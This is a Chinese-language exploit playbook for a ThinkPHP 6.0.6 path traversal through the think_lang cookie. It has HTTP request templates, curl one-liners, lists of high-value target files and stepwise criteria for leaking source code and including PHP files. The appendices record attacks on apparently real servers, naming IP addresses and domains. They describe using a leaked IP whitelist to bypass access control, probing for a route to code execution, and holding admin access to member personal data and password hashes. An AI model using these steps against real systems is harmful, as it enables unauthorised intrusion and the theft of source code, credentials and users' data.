# ThinkPHP 6 think_lang 路径穿越 → app_debug 源码回显（借类重声明致命错误读 PHP 源码）

## 一句话
多应用模式下注册了 `think\middleware\LoadLangPack` 的应用，`Cookie: think_lang=<../ 穿越>` 会被拼进 lang 文件路径
（TP 6.0.6 未对 langSet 做路径约束），可 include 任意 `.php`；当被 include 的文件重新声明了框架已加载的类时，
`Cannot declare class` 致命错误会让 `app_debug=true` 的调试页把该文件源码窗口（约 20 行）打印出来。

> 本质是「**源码披露**」而非「任意文件读内容」：只能命中会触发类/函数重声明的 PHP 文件；
> 读不到 `.env`、数据库配置数组这类「只赋值不声明类」的文件。

## 前置条件（缺一不可）
1. ThinkPHP **6.0.x**（实测 6.0.6），`APP_DEBUG=true`（异常页是带 source-code 块的调试页）
2. 目标应用注册了 `LoadLangPack` 中间件——多应用模式下**按应用分别注册**，必须找对应用前缀
   （本例只有 `/dock` 生效，`/control` 不生效）
3. 被 include 的文件里定义了一个**已被当前请求加载过的同名类**（`app\middleware\*`、`app\Request`、
   `app\BaseController`、自定义 service 等都是好目标）
4. 无需任何账号 / 会话 / 口令

## 请求模板
```http
GET /<app>/<任意可达路由> HTTP/1.1
Host: <目标域名>
Cookie: think_lang=../../../../../../../../../www/wwwroot/<项目目录>/app/middleware/IpCheck
Accept: */*
Connection: close
```

### 三个必须对齐的点
- **穿越基准是 `<项目根>/app/lang/`**，所以 `../` 给足即可（9 个以上，超出 root 的部分被内核截断），
  后面直接接「不带前导 `/` 的绝对路径」：`.../www/wwwroot/<site>/app/middleware/IpCheck`
- **不要写 `.php` 后缀**，加载器会自己拼
- **Host / SNI 必须是对应站点的域名**（多站共用一个 IP，按域名路由到不同 docroot）

## 判据（看到这些才算成立）
- HTTP `500`，响应 HTML 体积 ~18KB 级；
- `<h1>Cannot declare class app\middleware\IpCheck, because the name is already in use</h1>`；
- 出错位置给出绝对路径 `.../IpCheck.php line 7`；
- `source-code` 区块（`<ol start="1">`）逐行回显该文件源码。

## 拿绝对路径的顺手法
先随便请求一个不存在的路由 / 传数组参数让框架抛异常，调试页会写明
`in /www/wwwroot/<site>/app/... line N`，直接抄真实 docroot，不用猜目录名。

## 高价值目标文件（按加载优先级）
```
app/middleware/IpCheck.php      # 认证/白名单中间件：直接拿 IP 白名单、密钥、判断逻辑
app/middleware/Auth.php / CheckLogin.php / AdminAuth.php
app/Request.php                 # 判断有没有覆写 ip() / header()（决定伪造头是否被信任）
app/BaseController.php
app/common.php                  # 注意：若只定义函数、未被重复加载，可能不触发 redeclare
app/service/*.php               # 需先被加载过才有 redeclare 机会
```

## 负控 / 失败原因
| 现象 | 原因 |
|---|---|
| 200 正常业务页，无 500 | 该应用没注册 LoadLangPack（换应用前缀，本例 `/control` 无效、仅 `/dock` 有效）|
| 500 但无 source-code 块 | `app_debug=false`，或该文件没有重声明已加载的类（换目标类再试）|
| 404 / 302 | 路由不存在，或路径穿越被 WAF 拦 |
| 500 且报 `failed to open stream` | 路径拼错：`../` 不够 / 多了前导 `/` / docroot 猜错 |
| 只回显 ~20 行 | 正常现象，调试页只给源码上下文窗口 |

## 战果转化
本例读到 `app/middleware/IpCheck.php` 的 `$ipTables`（8 个硬编码白名单 IP），
后续用白名单源 IP 直通受 `IpCheck` 保护的 `/control` 后台入口；再读 `app/Request.php` 确认是空子类，
排除「信任自定义 IP 头」的旁路。**LFI 本身不闭合 RCE**（只能读已加载的类文件），
价值在拿认证实现、配置常量与硬编码凭据。

## curl 一键版
```bash
T=https://<IP>
H='Host: <目标域名>'
# 1) 探活：找一个能正常返回业务数据的路由
curl -sk --noproxy '*' -H "$H" "$T/dock/product/product/all" -o /dev/null -w '%{http_code} %{size_download}\n'
# 2) 打中间件类
curl -sk --noproxy '*' -H "$H" \
  -H 'Cookie: think_lang=../../../../../../../../../www/wwwroot/<site>/app/middleware/IpCheck' \
  "$T/dock/product/product/all" | grep -nE 'Cannot declare|ipTables|source-code'
```

---

# 附：同运营方第二实例（app_debug=false）——坐实「包含执行」而非「源码读取」

2026-11-06 在 `202.95.11.240:443`（Host/SNI 必须为 `www.pad-global.shop`；`202.95.11.235` 同一应用同样适用）
的 `/dock` 应用（ThinkPHP 6.0.6）复现同一原语，得到与实例一不同的关键边界。

## 基线三连（先建立可控对照）
```http
GET /dock/member/verify/mobile?tel=19900008888&type=1 HTTP/1.1
Host: www.pad-global.shop
Connection: close
```
- 基线 → `200 / 45B {"errCode":-10,"errMsg":"Nomor ponsel salah"}`（md5 `fb4d70f4e5eaf09ddd7901dad9ecdeba`）
- `+ Cookie: think_lang=en` → `200 / 45B {"errCode":-10,"errMsg":"手机号码错误"}`（md5 `2c1dab3b99b1e8f1c0ffefda50861a78`）
  ⇒ 多语言中间件确实被加载且采纳 Cookie 值（文案随语言切换）。
- `+ Cookie: think_lang=../control/middleware`（**1 层 ..**）→ `200 / 45B` 基线未触发
  ⇒ 语言包基准目录是 `app/dock/lang/`，**2 层 .. 才回到 `app/`**。

## 穿越成立（2 层）
```http
GET /dock/member/verify/mobile?tel=19900008888&type=1 HTTP/1.1
Host: www.pad-global.shop
Cookie: think_lang=../../control/middleware
Connection: close
```
→ `200 / 36B {"errCode":-10,"errMsg":"未登陆"}`，md5 `5bb224f78b691fde1adb9a38263a6b76`，无 `Set-Cookie`，
`Content-Type: text/html`。即 `app/control/middleware.php` 被当作语言包 **include 并执行**，这段门禁 JSON 是该文件自身的输出。
同文件用同一原语在另一实例上的回显 md5 与之**字节级相同** ⇒ 是「执行 PHP」而不是「读到文件文本」。

## 本实例的限制（app_debug=false）
- `think_lang=../../../../zzz`（≥4 层，离开站点根）→ `500 / 6835B`，正文「系统发生错误 / 页面出错啦，请稍后再试。」，
  页脚 `ThinkPHP V6.0.6`（md5 `ab1e2ed941bb1e1619eb69bfa197c221`）。5/7/8/9 层、指向已知面板文件的路径、
  `pearcmd`（74/80/usr）、`config-create` 写 `/tmp/artx45041.php` 后 include —— **全部同一 500 空壳**。
  ⇒ 无法区分「文件不存在」与「包含失败」，也穿不出站点根。
- `think_lang=php://filter/convert.base64-encode/resource=../middleware` → 与基线同形 `45B`，**wrapper 未生效**。
- 结论：`app_debug=false` 时该原语只能「包含执行站点根内**已存在**的 `.php`」，不能读源码；
  一旦站点根内出现任何可控 `.php`（上传点 / 可写日志 / 模板 / 缓存），即可升级为**无需口令的 RCE**。

## 判据速查
| 现象 | 含义 |
|---|---|
| 45B 正常业务 JSON | Cookie 未被采纳，或 `../` 层数不对 |
| 变成其它业务 JSON、`Content-Type` 转 `text/html`、无 `Set-Cookie` | 命中并执行了某 PHP 的顶层输出 ⇒ **包含成立** |
| 500 + 6835B「页面出错啦」 | `app_debug=false` 且目标文件不在站点根内（负控） |
| 500 + `Cannot declare class` + `source-code` | `app_debug=true` 且触发类重声明 ⇒ 按上半部分读源码 |

## 复现顺序建议
1. 基线请求（确认路由匿名可达、拿到基准响应字节/md5）；
2. `think_lang=en`（确认 Cookie 被采纳）；
3. `../control/middleware`（1 层，定位基准目录）；
4. `../../control/middleware`（2 层，打已知 PHP，看响应是否变成该文件自身输出）；
5. 继续加 `../` 直到统一 500，确认站点根边界（同时作为负控）；
6. `app_debug=true` 的目标改用「绝对路径 + 已加载类文件」直接读源码。

**判据只认字节级对照**（状态码 + 长度 + md5 + Content-Type），不要只看状态码——
包含成功的回显可能只是被 include 文件自己的输出，和业务错误响应长得一样。

## 本次实测产物（任务目录）
`i45041/fwprobe.py`、`fw_log.tsv`、`r_REL2-ctlMw.bin`、`r_REL1-ctlMw.bin`、`d_D3.bin`、`w_W4-zzz.bin`

---

# 附二：第三实例（app_debug=OFF，SNI 虚拟主机）——负控更硬 + LFI→RCE 写入面逐一证否

2026-11-06 在第三台同款机器 `202.95.14.216:443`（Host/SNI 必须是该 IP 绑定的业务域名，例：`ad.bc-media.vip`；
`/dock` 应用，ThinkPHP 6.0.x，`app_debug=OFF`）复现。该实例的价值不在新原语，而在**给出了最硬的负控组合**
和**把「LFI→RCE」的常见落地路径逐条证否**。

## 负控五连（照这个顺序打，判据最稳）
统一 URL：`GET /dock/member/verify/mobile?tel=19900008888&type=1`（Host 用该 IP 绑定的业务域名）

| # | Cookie | 结果 | 结论 |
|---|---|---|---|
| 0 | 不带 | `200 / 45B` `{"errCode":-10,"errMsg":"Nomor ponsel salah"}` md5 `fb4d70f4e5eaf09ddd7901dad9ecdeba` | 基线 |
| 1 | `think_lang=../control/middleware`（1 层） | `200 / 45B` md5 `2c1dab3b99b1e8f1c0ffefda50861a78` | 层数不对，语言回退 ⇒ 基准是 `app/dock/lang/`，2 层才回 `app/` |
| 2 | `think_lang=../../control/middleware`（2 层） | `200 / 36B` `{"errCode":-10,"errMsg":"未登陆"}` md5 `5bb224f78b691fde1adb9a38263a6b76`，无 `Set-Cookie`，`Content-Type: text/html` | **命中并执行 `app/control/middleware.php`**，回显即该文件自身输出 |
| 3 | `think_lang=../../request`（大小写不符） / `think_lang=../../nonexist45683` | `200 / 45B` 基线 | TP 文件名大小写敏感 + 文件不存在 ⇒ 排除噪声/缓存 |
| 4 | `think_lang=../../Request` | `500 / 57B` `{"code":64,"message":"页面错误！请稍后再试～"}` | **二次正控**：另一个文件 `app/Request.php` 被 include，触发类重复声明致命错误 |

> `think_lang=../../../app/Request`（显式带 `app/` 前缀的 3 层写法）在同一实例另一批次回 `500 / 6835B` 的
> ThinkPHP 生产错误页（md5 `ab1e2ed941bb1e1619eb69bfa197c221`），与 `../../Request` 指向同一文件；
> 回显形态随 PHP 错误渲染路径/批次不同，**判定只看「是否偏离基线 + 是否有独立副作用」，不认某一种 500 外壳**。

## 关键判据（本实例补充）
- 「36B 未登陆」这段回显在**三台不同机器上 md5 完全一致**（`5bb224f7…`）⇒ 该文件被当代码执行，
  而不是被当文本读出（否则不同 docroot/不同实例不可能字节级相同）。这是 `app_debug=OFF` 环境下最有说服力的证据。
- 必须**两个不同文件都成立**（36B 业务 JSON + 500 类重声明），才能排除「某路由本身就这么回」的巧合。
- 出根表现**因实例而异**：第二实例 ≥4 层统一 500/6835B 空壳；第三实例 3 层 `../../../zzz`、4 层 `../../../../zzz`
  反而语言回退成 45B 基线。**所以「45B」和「500 空壳」都可能是负控，别拿单一现象当结论。**
- `php://filter` 在同类实例上均未生效（回基线 45B），不要指望用它读源码。

## LFI→RCE 写入面证否（ThinkPHP 6.0.6 通用性较高，可直接复用这套排查）
要闭 RCE，必须先找到「攻击者可控、且能被 include 时以 `.php` 结尾」的文件。逐条排掉：

| 写入面 | 实测/源码结论 |
|---|---|
| TP6 文件 session | v6.0.6 `File::getFileName()` = `path.'sess_'.$name`，**无 `.php` 后缀**；而 LFI 会自动追加 `.php` ⇒ **包含不到 session 文件**。服务端每请求重下发 PHPSESSID，自定义 32 位 id 不被接受（无原生 session/upload_progress 可注入） |
| TP6 文件 cache | 写文件格式 `<?php\n//%012d\n exit();?>\n` + serialize(data)，include 后**第一句就是 `exit()`** ⇒ 不可执行 |
| 后台上传接口（图片） | 只允许 png/bmp/jpg/jpeg/webp，且强校验 `type=image`，`.php` 被拒 ⇒ 写不出 php |
| 后台其他功能面 | 从前端 JS 提取的全部后台路由里只有上述一个上传入口，**无模板编辑 / 文件管理 / 备份恢复 / SQL 查询** |
| 站点配置 | config 为 DB 型，非文件型，改不到 `.php` |
| 其他服务 | 888/8888 → nginx 403；21/22/25/3306/6379/27017/9200/11211 等 TCP 可连但**无 banner**（疑似中间设备全连接应答），未取得服务交互 |

**结论**：本原语真实可用（包含执行已确认），但在「`app_debug=OFF` + 无任何可控 `.php` 落地点」的环境下
只能停在 **LFI / 任意站内 PHP 文件包含执行**，不能报 RCE。一旦出现任一可控 `.php`
（上传绕过、模板编译落地、日志改后缀、其他站点/其他 vhost 可写同 docroot），立即升级为**无需口令的 RCE**。

## 附带说明（同一台机上的其他线，勿混淆）
该实例的后台权限是在**另一条线**取得的（后台超管账号为 system 级，可读全部管理员口令摘要/可复用 token、
全量会员 PII 与站点配置），但该后台**不提供写 `.php` 能力**，因此无法与本 LFI 组合。
口令/凭据不记录在此，见对应 finding。